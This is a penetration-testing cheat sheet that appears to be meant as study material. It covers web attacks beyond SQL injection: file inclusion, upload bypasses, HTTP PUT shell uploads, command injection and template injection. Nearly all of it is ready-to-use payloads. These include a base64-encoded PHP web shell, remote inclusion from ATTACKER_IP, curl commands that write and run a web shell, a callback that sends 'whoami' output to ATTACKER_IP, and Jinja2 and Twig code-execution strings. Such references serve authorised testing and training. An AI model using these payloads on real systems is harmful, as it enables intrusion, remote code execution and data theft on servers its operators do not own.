---
tool: Web attacks
slug: web-attacks
kind: technique
stages: [pre-compromise]
group: web
order: 60
targets: [windows, linux]
category: LFI, upload, command injection, SSTI
platforms: [web, linux]
services: [http, https]
ports: [80, 443, 8080, 8443]
tags: [web, lfi, rfi, file-upload, http-put, webdav, command-injection, ssti, xss]
attack: [T1190, T1059]
summary: The web flaws that turn a page into code execution or file read, beyond SQL injection. Local and remote file inclusion, upload bypasses, command injection and template injection, with the payloads to confirm each.
references:
  - PayloadsAllTheThings | https://github.com/swisskyrepo/PayloadsAllTheThings
  - OWASP Testing Guide | https://owasp.org/www-project-web-security-testing-guide/
---

## Local / remote file inclusion (LFI/RFI)

```text
# A parameter that loads a file. Read files, then escalate to code.
?page=../../../../etc/passwd
?page=....//....//etc/passwd            # filter bypass
?page=php://filter/convert.base64-encode/resource=index.php   # read source
?page=/var/log/apache2/access.log      # log poisoning -> RCE
?page=http://ATTACKER_IP/shell.txt      # RFI when allow_url_include=On
?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+
```

## File upload bypass

```text
# Get a web shell past a filter, then browse to it.
shell.php         ->  shell.phtml / .php5 / .phar / .pht      # extension allowlist
Content-Type: image/png                                       # spoof MIME
GIF89a; <?php system($_GET['c']); ?>                          # magic bytes + code
shell.php%00.png / shell.php.png / shell.pHp                  # null byte / double ext / case
.htaccess -> AddType application/x-httpd-php .xyz             # make .xyz run as PHP
```

## HTTP PUT upload (dangerous methods)

When the server allows the `PUT` method — a WebDAV mount, a misconfigured vhost, or a file server with an HTTP listener (Core FTP, HFS…) — you write a web shell straight into the web root with no upload form at all, then browse to it:

```bash
curl -ks -X OPTIONS https://TARGET/ -i | grep -i '^Allow'               # does it list PUT?
curl -k -X PUT --basic -u user:pass --data-binary @shell.php --path-as-is https://TARGET/shell.php
curl -k "https://TARGET/shell.php?c=whoami"                             # execute it
```

`--data-binary @file` sends the file byte-for-byte; `--path-as-is` stops curl collapsing `../` and `./`, so the same request also writes through a path-traversal into another directory. Add `-H "Host: TARGET"` if the listener is picky about the vhost.

## Command injection

A field whose value reaches a system command. Chain your own on with an operator; the full operator reference, filter and WAF bypasses (spaces, slashes, case, reversing, encoding) and the obfuscation tools are in the [command injection note](/cpts/#tool-command-injection):

```bash
127.0.0.1; whoami      | id      `id`      $(id)      %0a id      && id      || id
; ping -c 3 ATTACKER_IP          ; curl ATTACKER_IP/`whoami`      # blind: delay or callback
```

## Server-side template injection (SSTI)

```text
# Detect: does {{7*7}} render as 49?
{{7*7}}  ${7*7}  #{7*7}  <%= 7*7 %>
# Jinja2 (Python) to RCE
{{ cycler.__init__.__globals__.os.popen('id').read() }}
# Twig (PHP)
{{ ['id']|filter('system') }}
```

## Notes

Confirm the class of bug with a safe probe (`{{7*7}}`, a sleep, reading `/etc/passwd`) before weaponising. For SQL injection, reach for [sqlmap](/cpts/#tool-sqlmap). Map what the parameter touches (file, shell, template, query) and pick the matching payload. Only test applications in scope.
